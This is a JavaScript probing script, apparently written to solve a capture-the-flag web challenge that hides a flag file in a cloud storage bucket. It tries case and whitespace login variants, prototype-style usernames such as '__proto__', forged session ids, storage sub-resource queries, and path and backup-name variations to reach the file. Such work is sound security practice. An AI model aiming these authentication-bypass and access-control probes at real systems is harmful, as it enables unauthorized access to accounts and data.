import { req, register } from './cli.mjs';

const P = '/cos/blog-assets-1250000000/flag-part2.txt';
const code = t => (t.match(/<Code>([^<]+)<\/Code>/) || [, ''])[1] || t.replace(/\s+/g, ' ').slice(0, 100);
const L = (l, r) => console.log(String(r.status).padEnd(4), String(l).padEnd(50), '|', (code(r.text) || r.text).slice(0, 100));

console.log('=== 1. login normalization (control account) ===');
const U = 'Cas' + Math.random().toString(36).slice(2, 7), PW = 'Passw0rd!';
let r = await register(U, PW);
console.log('  register', U, '->', r.status, 'sid=', r.sid ? 'yes' : 'no');
for (const v of [U, U.toLowerCase(), U.toUpperCase(), ' ' + U + ' ', U + '\n', U + '\r']) {
  const x = await req('/api/login', { method: 'POST', body: { username: v, password: PW } });
  console.log('  login', JSON.stringify(v).padEnd(16), '->', x.status, x.text.slice(0, 60));
}

console.log('\n=== 2. JS object key usernames (__proto__ etc.) ===');
for (const u of ['__proto__', 'constructor', 'prototype', 'toString', 'valueOf', 'hasOwnProperty', '__defineGetter__']) {
  const rr = await req('/api/register', { method: 'POST', body: { username: u, password: 'Passw0rd!' } });
  console.log('  reg', u.padEnd(18), rr.status, rr.text.slice(0, 60), rr.sid || '');
  const lr = await req('/api/login', { method: 'POST', body: { username: u, password: 'Passw0rd!' } });
  console.log('  log', u.padEnd(18), lr.status, lr.text.slice(0, 60), lr.sid ? 'sid' : '');
  if (lr.sid) {
    const me = await req('/api/me', { sid: lr.sid });
    console.log('       me ->', me.text.slice(0, 80));
    L('       cos ->', await req(P, { sid: lr.sid }));
  }
}

console.log('\n=== 3. still alive? /api/me with old sid ===');
const me = await req('/api/me', { sid: r.sid });
console.log('  ', me.status, me.text.slice(0, 80));

console.log('\n=== 4. exotic sid values on /api/me and /cos ===');
for (const s of ['__proto__', 'constructor', 'prototype', 'toString', '0', 'null', 'undefined', 'admin', '', ' ', 'A'.repeat(32)]) {
  const a = await req('/api/me', { sid: s });
  const b = await req(P, { sid: s });
  console.log('  sid=' + JSON.stringify(s).padEnd(16), 'me:', a.status, a.text.slice(0, 45).padEnd(46), 'cos:', b.status, code(b.text).slice(0, 20));
}

console.log('\n=== 5. COS sub-resources / range / conditional ===');
for (const q of ['?acl', '?tagging', '?versioning', '?versions', '?policy', '?cors', '?location', '?lifecycle', '?object-acl', '?uploadId=x', '?versionId=null', '?response-content-disposition=inline'])
  L(q, await req(P + q));
L('Range: bytes=0-9', await req(P, { headers: { Range: 'bytes=0-9' } }));
L('If-None-Match: *', await req(P, { headers: { 'If-None-Match': '*' } }));
L('Accept-Encoding: identity', await req(P, { headers: { 'Accept-Encoding': 'identity' } }));

console.log('\n=== 6. key path shapes ===');
for (const k of ['x/flag-part2.txt', 'a/b/flag-part2.txt', './flag-part2.txt', '/flag-part2.txt', 'flag-part2.txt.', '.flag-part2.txt', 'flag-part2.txt~', 'flag-part2.txt.bak'])
  L(k, await req('/cos/blog-assets-1250000000/' + k));
